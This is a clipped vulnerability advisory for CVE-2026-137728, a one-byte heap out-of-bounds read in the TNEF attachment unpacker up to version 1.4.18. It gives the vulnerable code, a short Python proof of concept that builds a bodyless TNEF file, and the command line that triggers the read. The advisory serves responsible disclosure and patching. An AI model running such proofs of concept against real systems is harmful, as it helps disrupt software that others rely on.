---
title: TNEF <= 1.4.18 HEAP OUT-OF-BOUNDS READ WITH SINGLE-CHARACTER --BODY-PREF
source: https://www.rcesecurity.com/advisories/cve-2026-137728/
source_host: www.rcesecurity.com
clip_date: 2026-12-28T23:57:57+08:00
trace_id: 7f2c702a-ef83-44d4-a50e-9c37b215bc71
content_hash: 1c321f855abbf35680bc1da2fa099556704632e090b4553307e1aafac915178c
status: synced
tags: []
series: null
feed_source: RCE Security·漏洞研究
ai_summary: null
ai_summary_style: null
images_status:
  total: 0
  succeeded: 0
  failed_urls: []
notion_page_id: 44475244-d011-8188-a58a-e21d16fed09c
ioc:
  cves:
    - CVE-2026-137728
  cwes:
    - CWE-125
  hashes:
    - b7e9ba212d581ce023536ea05ebf4f3085346982
  domains: []
  tools: []
  techniques: []
---

## ADVISORY INFORMATION

-   **Product**: TNEF
-   **Vendor URL**: [https://github.com/verdammelt/tnef](https://github.com/verdammelt/tnef)
-   **CWE**: Out-of-bounds Read \[CWE-125\]
-   **Date found**: 2026-11-13
-   **Date published**: 2026-12-28
-   **CVSSv4 Score**: 6.9 (CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:N/VI:N/VA:L/SC:N/SI:N/SA:N)
-   **CVE**: CVE-2026-137728

## CREDITS

This vulnerability was discovered and researched by Julien Ahrens from RCE Security GmbH.

## VERSIONS AFFECTED

TNEF version 1.4.18 and below

## INTRODUCTION

TNEF is a program for unpacking MIME attachments of type “application/ms-tnef”. This is a Microsoft only attachment. TNEF stands “Transport Neutral Encapsulation Format”. Due to the proliferation of Microsoft Outlook and Exchange mail servers, more and more mail is encapsulated into this format. The TNEF program allows one to unpack the attachments which were encapsulated into the TNEF attachment. Thus alleviating the need to use Microsoft Outlook to view the attachment.

(from the vendor’s homepage)

## VULNERABILITY DETAILS

`parse_file()` indexes a single-character `--body-pref` string as though it always contained three preference characters. If the TNEF file has no matching message body, this reaches a one-byte heap out-of-bounds read.

An unauthenticated attacker with the ability to supply a bodyless TNEF file to a workflow configured with `--save-body --body-pref=r` can cause an out-of-bounds read.

In `src/main.c:109-115`, a one-character preference is accepted and duplicated into an exact-sized two-byte allocation:

```c
if (strlen(optarg) == 0 || strlen(optarg) > 3) { /* reject */ }
pref = strdup(optarg);
```

`src/tnef.c:365-368` then unconditionally indexes positions 0, 1, and 2:

```c
for (; i < 3; i++)
{
    File **files = get_body_files(body_filename, body_pref[i], &body);
```

For `"r"`, indices 0 and 1 are the character and NUL; index 2 is one byte past the allocation. The loop reaches index 2 when `get_body_files` finds no matching body and therefore does not break. For `"rh"`, index 2 is the allocated NUL byte, so no out-of-bounds read occurs.

## PROOF OF CONCEPT

The following Python script generates a minimal valid TNEF file with no message body:

```python
#!/usr/bin/env python3
"""
Generate a minimal valid TNEF file with no message body.

Usage: python3 poc_body_pref_overread.py [output.tnef]
"""

import argparse
from pathlib import Path
import struct


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("output", nargs="?", type=Path,
                        default=Path("poc-body-pref-overread.tnef"))
    args = parser.parse_args()
    with args.output.open("xb") as out:
        out.write(struct.pack("<IH", 0x223E9F78, 0x1234))
    print(f"Created {args.output} (6 bytes)")


if __name__ == "__main__":
    main()
```

Create the crafted TNEF file and run TNEF with a single-character body preference:

```bash
python3 poc_body_pref_overread.py
tnef --save-body --body-pref=r poc-body-pref-overread.tnef
```

AddressSanitizer reports a `heap-buffer-overflow` with READ of size 1.

## SOLUTION

Update TNEF to version 1.5.0 which fixes this vulnerability

## REPORT TIMELINE

-   2026-11-16: Discovery of the vulnerability
-   2026-11-16: Sent vulnerability details to project maintainer
-   2026-11-22: Maintainer fixes this vulnerability in commit b7e9ba212d581ce023536ea05ebf4f3085346982
-   2026-11-27: RedHat (responsible CNA) assigns CVE-2026-137728
-   2026-12-28: Public Disclosure
